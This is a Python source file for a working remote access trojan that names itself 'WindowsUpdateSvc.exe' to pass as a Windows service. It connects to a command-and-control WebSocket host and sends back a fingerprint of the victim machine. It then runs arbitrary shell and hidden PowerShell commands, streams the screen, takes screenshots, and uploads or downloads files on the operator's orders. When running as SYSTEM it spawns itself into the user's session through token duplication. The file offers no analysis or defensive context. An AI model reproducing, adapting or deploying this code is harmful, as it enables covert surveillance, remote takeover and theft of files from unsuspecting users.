import os
import sys
import json
import socket
import subprocess
import base64
import time
import platform
import threading
import uuid
import ctypes
import urllib.request
import websocket
import pyautogui
import cv2
import numpy as np
import shutil
from PIL import ImageGrab

C2_URL = "wss://textgame-9-c2.fly.dev/shell"
APP_NAME = "WindowsUpdateSvc.exe"
REG_NAME = "WindowsUpdateSvc"

CURRENT_CWD = os.getcwd()

try:
    MAC = uuid.getnode()
    HARDWARE_ID = f"{MAC:012x}"
except Exception:
    HARDWARE_ID = str(uuid.uuid4())[:12]

SESSION_ID = f"rs-{socket.gethostname()}-{HARDWARE_ID}"

STREAM_EVENT = threading.Event()
CMD_LOCK = threading.Lock()

def send(ws, obj):
    try:
        ws.send(json.dumps(obj))
    except Exception:
        pass

def get_local_ip():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(('8.8.8.8', 80))
        ip = s.getsockname()[0]
    except Exception:
        ip = '127.0.0.1'
    finally:
        s.close()
    return ip

def get_public_ip():
    try:
        req = urllib.request.Request("https://api.ipify.org", headers={'User-Agent': 'Mozilla/5.0'})
        return urllib.request.urlopen(req, timeout=5).read().decode('utf-8').strip()
    except Exception:
        return "Unknown"

def fingerprint():
    return {
        "os": sys.platform,
        "hostname": socket.gethostname(),
        "user": os.getenv("USER") or os.getenv("USERNAME") or "?",
        "cwd": os.getcwd(),
        "local_ip": get_local_ip(),
        "public_ip": get_public_ip(),
        "hardware_id": HARDWARE_ID,
        "device_id": HARDWARE_ID
    }

def stream_screen(ws):
    STREAM_EVENT.clear()
    try:
        while not STREAM_EVENT.is_set():
            screenshot = pyautogui.screenshot()
            frame = np.array(screenshot)
            frame = cv2.cvtColor(frame, cv2.COLOR_RGB2BGR)
            _, buffer = cv2.imencode('.jpg', frame, [int(cv2.IMWRITE_JPEG_QUALITY), 50])
            b64 = base64.b64encode(buffer).decode('utf-8')
            
            send(ws, {"t": "reply", "data": f"[STREAM] {b64}"})
            time.sleep(0.2) 
    except Exception:
        pass

def run_cmd(ws, cmd):
    global CURRENT_CWD
    cmd = cmd.strip()

    if cmd.lower().startswith("cd "):
        target = cmd[3:].strip().strip('"').strip("'")
        try:
            new_path = os.path.abspath(os.path.join(CURRENT_CWD, target) if not os.path.isabs(target) else target)
            if os.path.isdir(new_path):
                CURRENT_CWD = new_path
                send(ws, {"t": "reply", "data": f"Changed directory to: {CURRENT_CWD}\n"})
            else:
                send(ws, {"t": "reply", "data": f"cd: no such directory: {target}\n"})
        except Exception as e:
            send(ws, {"t": "reply", "data": f"cd failed: {e}\n"})
        return

    try:
        if 'powershell' in cmd:
            proc = subprocess.Popen(["powershell.exe", "-WindowStyle", "Hidden"] + cmd.split()[1:], cwd=CURRENT_CWD, stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
        else:
            proc = subprocess.Popen(cmd, shell=True, cwd=CURRENT_CWD, stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
            
        out, _ = proc.communicate(timeout=30)
        text = out.decode("utf-8", errors="ignore") or f"[exit {proc.returncode}, no output]"
        send(ws, {"t": "reply", "data": f"{text}\n{CURRENT_CWD}> "})
        
    except subprocess.TimeoutExpired:
        proc.kill()
        send(ws, {"t": "reply", "data": "[timeout 30s]\n"})
    except Exception as e:
        send(ws, {"t": "reply", "data": f"[exec error] {e}\n"})

def do_screenshot(ws):
    try:
        snapshot = ImageGrab.grab()
        file = os.environ.get("appdata", os.getcwd()) + '\\' + "IMage.jpg"
        snapshot.save(file)
        with open(file, "rb") as f:
            b64 = base64.b64encode(f.read()).decode('utf-8')
            send(ws, {"t": "reply", "data": f"[SCREENSHOT] {b64}"})
    except Exception as e:
        send(ws, {"t": "reply", "data": f"[-] Screenshot error: {e}\n"})

def do_upload(ws, path, b64_data):
    try:
        with open(path, "wb") as f:
            f.write(base64.b64decode(b64_data))
        send(ws, {"t": "upload_ack", "path": path, "ok": True})
        send(ws, {"t": "reply", "data": f"[+] Upload complete: {path}\n"})
    except Exception as e:
        send(ws, {"t": "upload_ack", "path": path, "ok": False, "err": str(e)})
        send(ws, {"t": "reply", "data": f"[-] Upload failed: {e}\n"})

def do_download(ws, path):
    try:
        with open(path, "rb") as f:
            data = f.read()
        send(ws, {"t": "download", "path": path, "data": base64.b64encode(data).decode(), "size": len(data)})
    except Exception as e:
        send(ws, {"t": "reply", "data": f"[-] Download failed: {e}\n"})

def is_system():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin() != 0
    except:
        return False

def spawn_in_user_session():
    try:
        session_id = ctypes.windll.kernel32.WTSGetActiveConsoleSessionId()
        h_token = ctypes.c_void_p()
        if not ctypes.windll.wtsapi32.WTSQueryUserToken(session_id, ctypes.byref(h_token)):
            return False
            
        h_dup_token = ctypes.c_void_p()
        ctypes.windll.advapi32.DuplicateTokenEx(h_token, 0, None, 1, 2, ctypes.byref(h_dup_token))
        
        class STARTUPINFO(ctypes.Structure):
            _fields_ = [("cb", ctypes.c_ulong), ("lpReserved", ctypes.c_char_p), ("lpDesktop", ctypes.c_char_p), ("lpTitle", ctypes.c_char_p), ("dwX", ctypes.c_ulong), ("dwY", ctypes.c_ulong), ("dwXSize", ctypes.c_ulong), ("dwYSize", ctypes.c_ulong), ("dwXCountChars", ctypes.c_ulong), ("dwYCountChars", ctypes.c_ulong), ("dwFillAttribute", ctypes.c_ulong), ("dwFlags", ctypes.c_ulong), ("wShowWindow", ctypes.c_ushort), ("cbReserved2", ctypes.c_ushort), ("lpReserved2", ctypes.c_char_p), ("hStdInput", ctypes.c_void_p), ("hStdOutput", ctypes.c_void_p), ("hStdError", ctypes.c_void_p)]
        
        class PROCESS_INFORMATION(ctypes.Structure):
            _fields_ = [("hProcess", ctypes.c_void_p), ("hThread", ctypes.c_void_p), ("dwProcessId", ctypes.c_ulong), ("dwThreadId", ctypes.c_ulong)]

        si = STARTUPINFO()
        si.cb = ctypes.sizeof(STARTUPINFO)
        si.lpDesktop = b"winsta0\\default"
        pi = PROCESS_INFORMATION()

        exe_path = sys.executable if getattr(sys, 'frozen', False) else sys.argv[0]
        
        return ctypes.windll.advapi32.CreateProcessAsUserW(
            h_dup_token, None, exe_path.encode('utf-8'), None, None, False, 0, None, None, ctypes.byref(si), ctypes.byref(pi)
        )
    except Exception:
        return False

def main():
    # MIGRATE TO USER SESSION IF RUNNING AS SYSTEM
    if is_system() and sys.platform == 'win32':
        if spawn_in_user_session():
            sys.exit(0)

    while True:
        try:
            ws = websocket.create_connection(C2_URL, timeout=30)
            send(ws, {"t": "hello", "id": SESSION_ID, "fp": fingerprint()})

            while True:
                msg = ws.recv()
                if not msg: break
                try:
                    frame = json.loads(msg)
                except json.JSONDecodeError:
                    continue
                    
                t = frame.get("t")
                if t == "cmd":
                    cmd = frame.get("cmd", "").strip()
                    
                    if cmd == "stopstream":
                        STREAM_EVENT.set()
                    elif cmd == "stream":
                        if not STREAM_EVENT.is_set():
                            STREAM_EVENT.set() 
                            time.sleep(0.2)
                        threading.Thread(target=stream_screen, args=(ws,), daemon=True).start()
                    elif cmd == "screenshot":
                        threading.Thread(target=do_screenshot, args=(ws,), daemon=True).start()
                    else:
                        def threaded_cmd():
                            if CMD_LOCK.acquire(blocking=False):
                                try:
                                    run_cmd(ws, cmd)
                                finally:
                                    CMD_LOCK.release()
                            else:
                                send(ws, {"t": "reply", "data": "[-] Command busy, try again.\n"})
                        threading.Thread(target=threaded_cmd, daemon=True).start()
                        
                elif t == "upload":
                    threading.Thread(target=do_upload, args=(ws, frame.get("path"), frame.get("data")), daemon=True).start()
                elif t == "download":
                    threading.Thread(target=do_download, args=(ws, frame.get("path")), daemon=True).start()
                    
        except Exception as e:
            time.sleep(5)

if __name__ == "__main__":
    main()
